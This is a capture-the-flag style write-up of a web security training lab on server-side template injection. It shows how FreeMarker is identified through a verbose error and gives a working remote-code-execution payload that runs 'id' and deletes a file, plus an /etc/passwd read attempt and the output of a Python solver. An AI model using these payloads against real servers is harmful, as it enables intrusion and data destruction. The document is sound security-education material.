# Lab: Server-side template injection using documentation

### Instructions

This lab is vulnerable to server-side template injection. To solve the lab, identify the template engine and use the documentation to work out how to execute arbitrary code, then delete the morale.txt file from Carlos's home directory.

You can log in to your own account using the following credentials:
`content-manager:C0nt3ntM4n4g3r`

### Solution

Logging in with the provided credentials we can click on an item in the shop and see an "Edit Template" feature.

This forwards us to: https://0ac800f003526b0f80825d2300ba002d.web-security-academy.net/product/template?productId=1

and gives us the ability to modify the product description.

We see from the existing description some templating is happening here:

```
<p>Get yourself a solid safety plan for escape, if not it's toxic inhalation for you!</p>
<p>Hurry! Only ${product.stock} left of ${product.name} at ${product.price}.</p>
```

We can edit `product.price` to `${7*7}`

Which when saved renders:

```
Hurry! Only 811 left of The Bucket of Doom at 49.
```

As of now though we still do not know what templating engine we're dealing with.

Trying a file read payload like:

```
${file_get_contents('/etc/passwd')}
```

Throws a verbose error:


```
Java stack trace (for programmers):
----
freemarker.core.InvalidReferenceException: [... Exception message was already printed; see it above ...]
	at freemarker.core.InvalidReferenceException.getInstance(InvalidReferenceException.java:134)
	at freemarker.core.UnexpectedTypeException.newDescriptionBuilder(UnexpectedTypeException.java:85)
	at freemarker.core.UnexpectedTypeException.<init>(UnexpectedTypeException.java:63)
	at freemarker.core.NonMethodException.<init>(NonMethodException.java:74)
	at freemarker.core.MethodCall._eval(MethodCall.java:67)
	at freemarker.core.Expression.eval(Expression.java:101)
	at freemarker.core.DollarVariable.calculateInterpolatedStringOrMarkup(DollarVariable.java:100)
	at freemarker.core.DollarVariable.accept(DollarVariable.java:63)
	at freemarker.core.Environment.visit(Environment.java:331)
	at freemarker.core.Environment.visit(Environment.java:337)
	at freemarker.core.Environment.process(Environment.java:310)
	at freemarker.template.Template.process(Template.java:383)
	at lab.actions.templateengines.FreeMarker.processInput(FreeMarker.java:58)
	at lab.actions.templateengines.FreeMarker.act(FreeMarker.java:42)
	at lab.actions.common.Action.act(Action.java:57)
	at lab.actions.common.Action.run(Action.java:39)
	at lab.actions.templateengines.FreeMarker.main(FreeMarker.java:23)
```

Looks like we've got Freemarker being used here.

We can try an RCE payload:

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

This successfully runs the `id` command:

```
Hurry! Only 435 left of The Bucket of Doom at $uid=12002(carlos) gid=12002(carlos) groups=12002(carlos) .
```

Let's update this to remove morale.txt:

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/morale.txt")}
```

Saving this new template deletes the file and marks the lab complete.

### Python Solution

See `ssti_03.py`

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Template_Injection/SSTI_03_server-side_template_injection_using_documentation]
└─$ python ssti_03.py https://0a9c000804a8d23880302b73009300fe.web-security-academy.net/
[*] Performing SSTI to delete /home/carlos/morale.txt
[+] Payload is: $<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/morale.txt")}
[+] Lab solved!
```